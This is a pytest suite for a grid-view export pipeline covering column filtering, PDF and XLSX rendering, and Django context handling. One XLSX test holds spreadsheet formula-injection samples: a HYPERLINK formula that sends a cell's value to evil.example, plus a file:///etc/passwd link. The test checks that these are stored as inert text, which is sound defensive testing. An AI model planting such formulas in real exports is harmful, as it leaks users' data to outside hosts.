"""GridViewSpec export pipeline tests."""

from __future__ import annotations

import io

import pytest

from grid_view_spec.export.columns import (
    ResolvedExportTable,
    resolve_export_column_ids,
    resolve_export_table,
)
from grid_view_spec.export.context import ExportContextLike
from grid_view_spec.export.meta import build_export_meta_lines
from grid_view_spec.export.payload import build_export_payload
from grid_view_spec.export.pipeline import render_pdf_html, render_xlsx_report
from grid_view_spec.export.print import grid_table_print_context
from grid_view_spec.export.registry import (
    ExportTableNotFoundError,
    GridViewExportJob,
    clear_pdf_exports,
    clear_xlsx_exports,
    get_pdf_export,
    get_xlsx_export,
    register_pdf_export,
    register_xlsx_export,
)
from grid_view_spec.export.xlsx import XlsxCell, XlsxReport, XlsxSheet, render_xlsx_workbook
from grid_view_spec.hosts.memory import InMemoryHost
from grid_view_spec.types.export_context import ExportRequestContext
from grid_view_spec.types.filters_v2 import GridViewFilter, GridViewFilters, GridViewFilterState
from grid_view_spec.types.header import GridViewHeader
from grid_view_spec.types.host import GridViewHost
from grid_view_spec.types.layout import GridViewArea, GridViewLayout
from grid_view_spec.types.spec import GridViewSpec
from grid_view_spec.types.table_v2 import (
    GridViewColumn,
    GridViewColumnGroup,
    GridViewTable,
    GridViewTableHeader,
)
from grid_view_spec.types.toolbar import GridViewSearch, GridViewToolbar

pytest.importorskip("jinja2")


def _translation_host() -> InMemoryHost:
    return InMemoryHost(
        translations={
            "export.meta.search": "Search: %(query)s",
            "export.meta.filters": "Filters: %(filters)s",
            "export.meta.filter_part": "%(label)s: %(values)s",
        }
    )


def _export_spec() -> GridViewSpec:
    filters = GridViewFilters(
        id="page_filters",
        schema=(
            GridViewFilter(
                id="period",
                label="Period",
                param="period",
                type="select",
                options=(),
            ),
        ),
        state=GridViewFilterState(),
    )
    return GridViewSpec(
        id="records",
        blocks=(
            GridViewHeader(id="page_header", title="Records"),
            filters,
            GridViewToolbar(
                id="toolbar_records",
                search=GridViewSearch(),
                filters="page_filters",
                target="records",
            ),
            GridViewTable(
                id="records",
                backend="simple",
                columns=(
                    GridViewColumn(id="name", label="Name", field="name"),
                    GridViewColumn(id="amount", label="Amount", field="amount", hidden=True),
                ),
            ),
        ),
        layout=GridViewLayout(
            root=GridViewArea(id="root", blocks=("page_header", "toolbar_records", "records"))
        ),
    )


def _sample_rows() -> tuple[dict[str, int | str], ...]:
    return ({"name": "Alpha", "amount": 1}, {"name": "Beta", "amount": 2})


def _filtered_export_ctx() -> ExportRequestContext:
    return ExportRequestContext(
        query={"export_cols": "name", "q": "Alpha", "period": "2024-01"},
        table_id="records",
    )


def test_pipeline_module_has_no_runtime_xlsx_report_binding() -> None:
    import grid_view_spec.export.pipeline as pipeline_mod

    assert "XlsxReport" not in pipeline_mod.__dict__


def test_django_export_context_delegates_export_context_like() -> None:
    import inspect

    from grid_view_spec.backends.django.export import DjangoExportContext
    from grid_view_spec.export.context import ExportContextLike
    from grid_view_spec.types.export_context import ExportRequestContext

    ctx = ExportRequestContext(
        query={"export_cols": "name", "q": "Alpha"},
        subtitle="Sub",
        table_id="records",
        builder="my_builder",
    )
    pytest.importorskip("django")
    from django.test import RequestFactory

    request = RequestFactory().get("/export/?builder=my_builder&q=Alpha&export_cols=name")
    django_ctx = DjangoExportContext(request=request, _base=ctx)

    assert django_ctx.builder_key() == "my_builder"
    assert django_ctx.search_query() == "Alpha"
    assert django_ctx.export_col_ids() == ("name",)
    assert django_ctx.table_id == "records"
    assert django_ctx.subtitle == "Sub"

    protocol_members = {
        name for name, _value in inspect.getmembers(ExportContextLike) if not name.startswith("_")
    }
    for member in protocol_members:
        assert hasattr(django_ctx, member), f"DjangoExportContext missing {member!r}"

    # ``query`` keeps the first value of a repeated key; the named fields keep the last one.
    repeated = RequestFactory().get("/export/?status=new&status=paid&builder=a&builder=b%20")
    from_request = DjangoExportContext.from_request(repeated, table_id="records")
    assert from_request.query == {"status": "new", "builder": "a"}
    assert (from_request.builder_key(), from_request.table_id) == ("b", "records")
    assert from_request.request.GET.getlist("status") == ["new", "paid"]


@pytest.mark.parametrize(
    ("query", "names"),
    [
        ({"q": "Alpha", "period": "2024-01"}, ("Alpha",)),
        ({"col_q": '{"name": {"values": ["Alpha"], "match": "exact"}}'}, ("Alpha",)),
        ({"col_q": '{"name": {"values": []}}'}, ()),
        ({"col_q": '{"name": "^al"}'}, ("Alpha",)),
        ({"col_q": '{"name": "ta$"}'}, ("Beta",)),
        ({"col_q": '{"name": "!alpha"}'}, ("Beta", "Gamma")),
        ({"col_q": '{"name": "empty"}'}, ()),
        # ``amount`` is hidden and not exported; its filter still selects rows.
        ({"col_q": '{"amount": ">1000"}'}, ("Beta",)),
        ({"col_q": '{"amount": "400..600"}'}, ("Gamma",)),
        ({"col_q": '{"amount": {"mode": "empty"}}'}, ("Alpha",)),
        ({"col_q": '{"amount": {"mode": "non_empty"}}'}, ("Beta", "Gamma")),
        ({"col_q": '{"tags": {"values": ["lab"]}}'}, ("Alpha", "Gamma")),
    ],
)
def test_resolve_export_table_honors_export_cols_and_search(
    query: dict[str, str], names: tuple[str, ...]
) -> None:
    table = GridViewTable(
        id="records",
        backend="simple",
        columns=(
            GridViewColumn(id="name", label="Name", field="name"),
            GridViewColumn(
                id="amount",
                label="Amount",
                field="amount",
                hidden=True,
                filter=GridViewFilter(id="amount", label="Amount", param="amount", type="number"),
            ),
            GridViewColumn(
                id="tags",
                label="Tags",
                field="tags",
                hidden=True,
                filter=GridViewFilter(id="tags", label="Tags", param="tags", type="set"),
                extra={"filter_match": "any_token"},
            ),
        ),
    )
    spec = GridViewSpec(
        id="records",
        blocks=(table,),
        layout=GridViewLayout(root=GridViewArea(id="root", blocks=("records",))),
    )
    rows: tuple[dict[str, int | str], ...] = (
        {"name": "Alpha", "amount": 0, "tags__filter_tokens": '["lab"]'},
        {"name": "Beta", "amount": 2000, "tags__filter_tokens": '["xray"]'},
        {"name": "Gamma", "amount": 500, "tags__filter_tokens": '["xray", "lab"]'},
    )
    ctx = ExportRequestContext(query={"export_cols": "name", **query}, table_id="records")

    resolved = resolve_export_table(spec, rows, ctx)

    assert resolved is not None
    assert [col.id for col in resolved.columns] == ["name"]
    assert tuple(row["name"] for row in resolved.rows) == names


def test_build_export_meta_lines_from_filters_and_search() -> None:
    spec = _export_spec()
    ctx = ExportRequestContext(query={"q": "Alpha", "period": "2024-01"})
    lines = build_export_meta_lines(spec, ctx, _translation_host())
    assert any("Alpha" in line for line in lines)
    assert any("Period" in line for line in lines)


def test_spec_pdf_pipeline_renders_table_rows() -> None:
    spec = _export_spec()
    host = InMemoryHost()
    ctx = _filtered_export_ctx()

    def builder(host: GridViewHost, export_ctx: ExportContextLike) -> GridViewExportJob:
        _ = host
        _ = export_ctx
        return GridViewExportJob(spec=spec, rows=_sample_rows(), table_id="records")

    clear_pdf_exports()
    register_pdf_export("demo", builder)
    html, payload = render_pdf_html(host, ctx, get_pdf_export("demo"))
    assert payload.table is not None
    assert payload.resolved is not None
    assert len(payload.resolved.rows) == 1
    assert "Alpha" in html
    assert "Beta" not in html
    clear_pdf_exports()


def test_spec_xlsx_pipeline_renders_filtered_rows() -> None:
    spec = _export_spec()
    host = _translation_host()
    ctx = _filtered_export_ctx()

    def builder(host: GridViewHost, export_ctx: ExportContextLike) -> GridViewExportJob:
        _ = host
        _ = export_ctx
        return GridViewExportJob(spec=spec, rows=_sample_rows(), table_id="records")

    clear_xlsx_exports()
    register_xlsx_export("demo", builder)
    report, payload = render_xlsx_report(host, ctx, get_xlsx_export("demo"))
    sheet = report.sheets[0]
    assert payload.resolved is not None
    assert [col.id for col in payload.resolved.columns] == ["name"]
    assert sheet.header_rows == (("Name",),)
    assert sheet.data_rows == (("Alpha",),)
    clear_xlsx_exports()


@pytest.mark.parametrize("engine", ["xlsxwriter", "openpyxl"])
def test_xlsx_strings_stay_text_and_other_values_keep_their_type(engine: str) -> None:
    openpyxl = pytest.importorskip("openpyxl")
    pytest.importorskip(engine)
    texts = (
        '=HYPERLINK("http://evil.example/?"&A1,"open")',
        "{=1+1}",
        "http://evil.example",
        "mailto:a@evil.example",
        "internal:Data!A1",
        "external:\\\\evil\\share.xlsx",
        "file:///etc/passwd",
        "#N/A",
        "007",
    )
    typed: tuple[XlsxCell, ...] = (1, 1.5, True)
    sheet = XlsxSheet(
        name="Data",
        title_rows=(("=title",),),
        header_rows=(("=header",),),
        data_rows=(texts, typed),
        footer_rows=(("{=footer}",),),
    )

    payload = render_xlsx_workbook(XlsxReport(sheets=[sheet]), engine=engine)
    worksheet = openpyxl.load_workbook(io.BytesIO(payload))["Data"]
    rows = [[cell for cell in row if cell.value is not None] for row in worksheet.iter_rows()]
    cells = [cell for row in rows for cell in row]

    assert [(cell.value, cell.data_type) for cell in cells] == [
        *((text, "s") for text in ("=title", "=header", *texts)),
        (1, "n"),
        (1.5, "n"),
        (True, "b"),
        ("{=footer}", "s"),
    ]
    assert not any(cell.hyperlink for cell in cells)


def test_spec_xlsx_pipeline_replays_filter_meta_lines() -> None:
    spec = _export_spec()
    host = _translation_host()
    ctx = _filtered_export_ctx()

    def builder(host: GridViewHost, export_ctx: ExportContextLike) -> GridViewExportJob:
        _ = host
        _ = export_ctx
        return GridViewExportJob(spec=spec, rows=_sample_rows(), table_id="records")

    clear_xlsx_exports()
    register_xlsx_export("demo", builder)
    report, payload = render_xlsx_report(host, ctx, get_xlsx_export("demo"))
    assert any("Alpha" in line for line in payload.meta_lines)
    assert any("Period" in line for line in payload.meta_lines)
    title_text = " ".join(str(cell) for row in report.sheets[0].title_rows for cell in row)
    assert "Period" in title_text
    clear_xlsx_exports()


def test_resolve_export_column_ids_empty_when_no_exportable_columns() -> None:
    table = GridViewTable(
        id="records",
        columns=(
            GridViewColumn(id="name", label="Name", field="name", hidden=True),
            GridViewColumn(id="amount", label="Amount", field="amount", exportable=False),
        ),
    )
    assert resolve_export_column_ids(table, None) == ()
    assert resolve_export_column_ids(table, ("name", "amount")) == ()


def test_print_context_builds_grouped_header_rows() -> None:
    table = GridViewTable(
        id="records",
        columns=(
            GridViewColumn(id="a", label="A", field="a"),
            GridViewColumn(id="b", label="B", field="b"),
        ),
        header=GridViewTableHeader(
            groups=(GridViewColumnGroup(id="g1", label="Group", columns=("a", "b")),),
            groups_order=("g1",),
        ),
    )
    resolved = ResolvedExportTable(
        table=table,
        columns=table.columns,
        rows=({"a": "1", "b": "2"},),
    )
    print_ctx = grid_table_print_context(resolved)
    assert len(print_ctx["header_rows"]) == 2
    assert print_ctx["header_rows"][0][0]["label"] == "Group"
    assert print_ctx["header_rows"][0][0]["colspan"] == 2
    assert print_ctx["header_rows"][1][0]["label"] == "A"


def test_render_xlsx_report_requires_resolved_simple_table() -> None:
    spec = GridViewSpec(
        id="no-table",
        blocks=(GridViewHeader(id="page_header", title="Only header"),),
        layout=GridViewLayout(root=GridViewArea(id="root", blocks=("page_header",))),
    )
    host = InMemoryHost()
    ctx = ExportRequestContext(table_id="missing")

    def builder(host: GridViewHost, export_ctx: ExportContextLike) -> GridViewExportJob:
        _ = host
        _ = export_ctx
        return GridViewExportJob(spec=spec, rows=(), table_id="missing")

    clear_xlsx_exports()
    register_xlsx_export("empty", builder)
    with pytest.raises(ExportTableNotFoundError, match="resolved simple table block"):
        render_xlsx_report(host, ctx, get_xlsx_export("empty"))
    clear_xlsx_exports()


def test_build_export_payload_resolves_simple_table_block() -> None:
    spec = _export_spec()
    host = InMemoryHost()
    ctx = ExportRequestContext(table_id="records")
    payload = build_export_payload(spec, ({"name": "Alpha"},), ctx, host=host)
    assert payload.resolved is not None
    assert payload.table is not None
    assert payload.title == "Records"
